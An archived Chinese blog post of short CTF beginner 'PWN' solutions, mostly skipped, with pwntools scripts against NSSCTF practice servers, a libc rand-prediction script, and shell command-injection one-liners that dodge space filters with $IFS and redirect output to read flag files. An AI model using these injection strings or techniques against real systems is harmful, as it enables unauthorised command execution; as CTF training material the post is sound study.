---
title: PWN入门-入门泛做题
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/02/13/PWN%E5%85%A5%E9%97%A8-%E5%85%A5%E9%97%A8%E6%B3%9B%E5%81%9A%E9%A2%98
published_at: '2024-02-13'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- PWN
summary: PWN入门-入门泛做题[LitCTF 2023]只需要nc一下~Dockerfile [NISACTF 2022]ReorPwn?略。 [HNCTF 2022 Week1]easync略。 [SWPUCTF 2022 新生赛]Does
  your nc work？略。 [HGAME 2023 week1]test_nc略...
license: 版权归原作者所有
content_hash: sha256:eb3eaa8a8ae546ae77b9a0358a7c201ab25d5f469030e509611ee5a7177e1c5a
---

> **原文标题**：PWN入门-入门泛做题
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/02/13/PWN%E5%85%A5%E9%97%A8-%E5%85%A5%E9%97%A8%E6%B3%9B%E5%81%9A%E9%A2%98>
> **发布日期**：2024-02-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [LitCTF 2023]只需要nc一下~

Dockerfile

## [NISACTF 2022]ReorPwn?

略。

## [HNCTF 2022 Week1]easync

略。

## [SWPUCTF 2022 新生赛]Does your nc work？

略。

## [HGAME 2023 week1]test_nc

略。

## [GDOUCTF 2023]EASY PWN

应该是ret2text，但是题出的有问题…

## [LitCTF 2023]口算题卡

```python
from pwn import *
context(log_level='debug')
p=remote("node4.anna.nssctf.cn",28864)
for i in range(0,100):
    p.recvuntil("What is ")
    line_get=p.recvline().strip().strip(b'?').decode()
    ans=str(eval(line_get)).encode()
    p.sendline(ans)
p.interactive()
```

## [HUBUCTF 2022 新生赛]singout

```bash
a=g;tac$IFS$9fla$a.txt
```

## [HNCTF 2022 Week1]ezcmp

```python
from pwn import *
context(log_level='debug',os='linux',arch='amd64')
p=remote("node5.anna.nssctf.cn",28511)
payload1=flat([0x144678aadc0e4072,0x84b6e81a4c7eb0e2,0xf426588abcee2052,0x0000c8cb2c5e90c2])
p.sendline(payload1)
p.interactive()
```

## [GDOUCTF 2023]真男人下120层

```python
from pwn import *
from ctypes import *
context(log_level='debug',os='linux',arch='amd64')
ctype=cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
ctype.srand(int(ctype.time()))
ctype.srand(ctype.rand()%3-1522127470)
p=remote("node4.anna.nssctf.cn",28273)
for i in range(120):
    p.recvuntil("Floor")
    payload1=str(ctype.rand()%4+1)
    p.sendline(payload1)
p.interactive()
```

## [FSCTF 2023]nc

```bash
exec 1>&0;tac fla*
```

## [MoeCTF 2022]shell

略。
